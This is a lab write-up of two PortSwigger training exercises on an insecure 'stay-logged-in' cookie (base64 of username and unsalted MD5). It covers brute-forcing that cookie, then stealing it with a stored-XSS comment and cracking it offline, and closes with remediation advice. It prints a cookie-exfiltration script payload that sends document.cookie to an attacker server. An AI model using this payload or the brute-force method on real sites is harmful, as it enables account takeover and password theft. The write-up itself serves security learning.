# The cookie that holds a password

`lab` · `authentication` · `2026-01` · `portswigger web security academy`

![A large cookie with a bite taken out of it, and a key baked inside](cookie-that-holds-a-password.px.png)

"Stay logged in" gives the browser a cookie. In this site the cookie is the user's name and a fast hash of the password. I used it in two labs: once to guess a password, and once to steal the cookie and crack it at home.

I did the labs. AI only wrote this page.

## The problem in one picture

```text
 d2llbmVyOjUxZGMzMGRkYzQ3M2Q0M2E2MDExZTllYmJhNmNhNzcw
        │  base64, which hides nothing
        ▼
 wiener : 51dc30ddc473d43a6011e9ebba6ca770
   │                 │
  name          md5("peter"), the password of my own account
```

The cookie looks random. It has nothing random in it. Anyone who knows the recipe can bake one for another user.

## Step 1: Read my own cookie

I logged in with the test account and the box checked. The answer sets two cookies:

| Cookie | HttpOnly | Expires |
|---|---|---|
| `session` | yes | with the browser |
| `stay-logged-in` | **no** | in the year 3000 |

Burp Decoder turns the second one into `wiener:` and 32 hex characters. That length suggests MD5. A public hash table gave `peter` at once, which is the password I had just typed. So the recipe is:

```text
 base64( name + ":" + md5(password) )
```

## Lab 1: Bake a cookie for carlos

I did not guess at the login page. I asked for `/my-account?id=carlos` with a new cookie each time, and no session. Burp Intruder can follow the recipe by itself, with three rules for each password in a list of 100:

```text
 password ──▶ MD5 ──▶ add "carlos:" in front ──▶ base64 ──▶ cookie
```

Ninety-nine of them can fail. Only one has to be right:

| Request | Status | Length |
|---|---|---|
| 14 | 200 | 3346 |
| the others | 302 | 173 |

Request 14 opened the account page of carlos.

The login form never saw these guesses. If it had a limit on failed logins, the limit would not have counted them.

## Lab 2: Steal the cookie, then crack it

Here the blog has a second flaw. A comment is stored and shown without cleaning. I tested it with `<script>alert(1)</script>`, and the box appeared. Then I left this comment, with the address of the lab's own test server:

```html
<script>document.location='https://<my server>/'+document.cookie</script>
```

```text
 me ── comment ──▶ blog
                    │   carlos opens the post
                    ▼
              his browser ── his cookie ──▶ my server's log
                                                │
        password ◀── hash table ◀── md5 ◀── base64 decode
```

A visit from another address appeared in my log, with `stay-logged-in` in it. This works only because that cookie has no `HttpOnly` flag. The `session` cookie has the flag, and a script cannot read it.

I decoded the cookie, and the hash was already in the public table. The password was a common phrase. With the real password I could do what a stolen cookie could not: the site asks for it before it deletes an account, and that was the goal of the lab.

## Why it worked

MD5 is made to be fast, and there is no salt. So the same password always gives the same hash, and somebody has already calculated the common ones. The cracking took one web form and no computer power of mine.

## How to fix it

- Make the cookie a long random number. Keep it on the server beside the user, with an end date.
- Never put a password in a cookie, in any form. A hash is a form.
- Set `HttpOnly`, `Secure` and `SameSite` on every cookie that logs a user in.
- Count failed cookies in the same way as failed logins.
- Clean comments when they are shown, and add a content security policy as a second wall.
- Store passwords with a slow, salted hash such as Argon2id or bcrypt.

The labs: [Brute-forcing a stay-logged-in cookie](https://portswigger.net/web-security/authentication/other-mechanisms/lab-brute-forcing-a-stay-logged-in-cookie) and [Offline password cracking](https://portswigger.net/web-security/authentication/other-mechanisms/lab-offline-password-cracking), training targets made for this.
